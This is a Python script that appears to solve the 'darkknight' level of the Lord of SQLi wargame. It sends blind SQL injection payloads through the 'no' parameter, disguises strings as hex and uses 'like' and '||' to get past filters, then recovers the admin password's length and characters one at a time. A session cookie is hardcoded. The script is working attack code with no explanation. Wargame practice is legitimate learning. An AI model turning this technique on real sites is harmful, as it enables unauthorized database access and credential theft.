import requests
import string

url = "https://los.rubiya.kr/chall/darkknight_5cfbc71e68e09f1b039a8204d1a81456.php"

def req(no, pw='a'):
    res = requests.get(url, params={
        'pw': pw,
        'no': no
    }, cookies={'PHPSESSID': 's1h4qs10v99tktgiae1r1lh65h'})

    return res.text

def obf(s):
    return f'0x{s.encode().hex()}'

def leak(payload):
    resp = req(f"1 || id like {obf('admin')} && {payload} #")

    return "hello admin" in resp.lower()

length = 1

while True:
    print("Trying:", length)
    
    if leak(f'cast(length(pw) as char) like "{length}"'):
        print("Length:", length)
        break

    length += 1

password = ''
charset = string.digits + string.ascii_letters

for _ in range(length):
    for char in charset:
        print("Trying:", char, '|', password)

        match = f'{password}{char}%'
    
        if leak(f"binary pw like {obf(match)}"):
            password += char
            break

print("Password:", password)

print(req(1, password))